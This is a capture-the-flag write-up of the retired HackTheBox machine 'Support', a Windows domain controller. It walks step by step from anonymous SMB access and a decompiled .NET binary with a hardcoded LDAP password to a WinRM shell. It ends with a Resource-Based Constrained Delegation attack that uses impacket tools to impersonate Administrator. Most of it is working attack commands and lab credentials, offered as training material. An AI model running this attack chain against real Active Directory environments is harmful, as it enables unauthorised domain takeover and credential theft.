# Support — HackTheBox Writeup

| Field | Detail |
|---|---|
| **OS** | Windows (Active Directory) |
| **Difficulty** | Easy |
| **Status** | Retired |
| **IP** | 10.10.11.174 |

---

## Box Info

Support is a Windows Domain Controller machine. Foothold comes from anonymous SMB access to a share containing a .NET binary with hardcoded LDAP credentials. After decompiling the binary, LDAP enumeration reveals a user's password stored in an AD attribute. BloodHound analysis then reveals an RBCD (Resource-Based Constrained Delegation) attack path to Domain Admin.

---

## Enumeration

### Nmap

```bash
nmap -sC -sV -oN nmap/initial 10.10.11.174
```

```
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped
3268/tcp open  ldap
5985/tcp open  http          Microsoft HTTPAPI 2.0 (WinRM)
```

Classic Windows Domain Controller fingerprint: DNS, Kerberos, LDAP, SMB, WinRM. Domain name from LDAP banner: `support.htb`.

### SMB Anonymous Access

```bash
smbclient -L //10.10.11.174 -N
```

```
ADMIN$, C$, IPC$, NETLOGON, support-tools, SYSVOL
```

`support-tools` allows anonymous read:

```bash
smbclient //10.10.11.174/support-tools -N
smb: \> ls
  UserInfo.exe
  ...
smb: \> get UserInfo.exe
```

### Binary Reverse Engineering

`UserInfo.exe` is a .NET binary — loaded it into **dnSpy**:

Navigating the decompiled code, `LdapQuery` class constructor:

```csharp
this.ldapPassword = Protected.getPassword();
```

`Protected.getPassword()` XOR-decodes a hardcoded byte array with a hardcoded key `armando`:

```csharp
byte[] encoded = new byte[] { 0xb9, 0xca, 0xf2, ... };
// XOR with "armando"
```

Decoded password: `nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz`

LDAP username from the same class: `ldap@support.htb`

### LDAP Enumeration

```bash
ldapsearch -x -H ldap://10.10.11.174 \
  -D "ldap@support.htb" \
  -w "nvEfEK16^1aM4\$e7AclUf8x\$tRWxPWO1%lmz" \
  -b "DC=support,DC=htb" "(objectClass=person)" info
```

In the results, the `support` user's `info` attribute (a freeform AD field) contained:

```
Ironside47pleasure40Watchful
```

---

## Foothold

Tested `support:Ironside47pleasure40Watchful` over WinRM:

```bash
evil-winrm -i 10.10.11.174 -u support -p 'Ironside47pleasure40Watchful'
```

Shell as `support`. User flag in `C:\Users\support\Desktop\user.txt`.

---

## Privilege Escalation

### BloodHound Enumeration

```bash
# Collect AD data
bloodhound-python -u support -p 'Ironside47pleasure40Watchful' \
  -ns 10.10.11.174 -d support.htb -c All
```

Loaded JSON files into BloodHound. Analysis:

- `support` is a member of `Shared Support Accounts`
- `Shared Support Accounts` has **GenericAll** over the Domain Controller (`DC.support.htb`)

**GenericAll on a computer object** enables a Resource-Based Constrained Delegation (RBCD) attack.

### RBCD Attack

**Step 1 — Create a fake computer account:**

```bash
impacket-addcomputer support.htb/support:'Ironside47pleasure40Watchful' \
  -computer-name 'FAKE01$' -computer-pass 'FakePass123!'
```

**Step 2 — Write `msDS-AllowedToActOnBehalfOfOtherIdentity` on the DC:**

```powershell
# In evil-winrm session as support
Set-ADComputer DC -PrincipalsAllowedToDelegateToAccount FAKE01$
```

**Step 3 — Get a service ticket for Administrator using S4U:**

```bash
impacket-getST support.htb/FAKE01\$:'FakePass123!' \
  -spn cifs/dc.support.htb \
  -impersonate Administrator \
  -dc-ip 10.10.11.174
```

Output: `Administrator@cifs_dc.support.htb@SUPPORT.HTB.ccache`

**Step 4 — Use the ticket:**

```bash
export KRB5CCNAME=Administrator@cifs_dc.support.htb@SUPPORT.HTB.ccache
impacket-wmiexec -k -no-pass administrator@dc.support.htb
```

Administrator shell. Flag in `C:\Users\Administrator\Desktop\root.txt`.

---

## Key Learnings

- **Anonymous SMB** is often overlooked in hardening — always enumerate shares without credentials first
- **Hardcoded credentials in binaries** survive decompilation; `.NET` is especially easy to reverse with dnSpy
- **AD `info` / `description` fields** are commonly used to store temporary passwords; always enumerate every attribute
- **GenericAll on a computer object** is a dangerous ACL that enables RBCD — BloodHound finds these paths automatically
- **RBCD** is a powerful delegation abuse that doesn't require the attacker to have any special Kerberos privileges of their own

---

## Tools Used

| Tool | Purpose |
|---|---|
| Nmap | Service/port enumeration |
| smbclient | Anonymous SMB share enumeration |
| dnSpy | .NET binary decompilation |
| ldapsearch | LDAP user/attribute enumeration |
| evil-winrm | WinRM shell access |
| BloodHound + bloodhound-python | AD attack path analysis |
| Rubeus / impacket-addcomputer | Fake computer account creation |
| impacket-getST | S4U Kerberos ticket request (RBCD) |
| impacket-wmiexec | Pass-the-ticket shell as Administrator |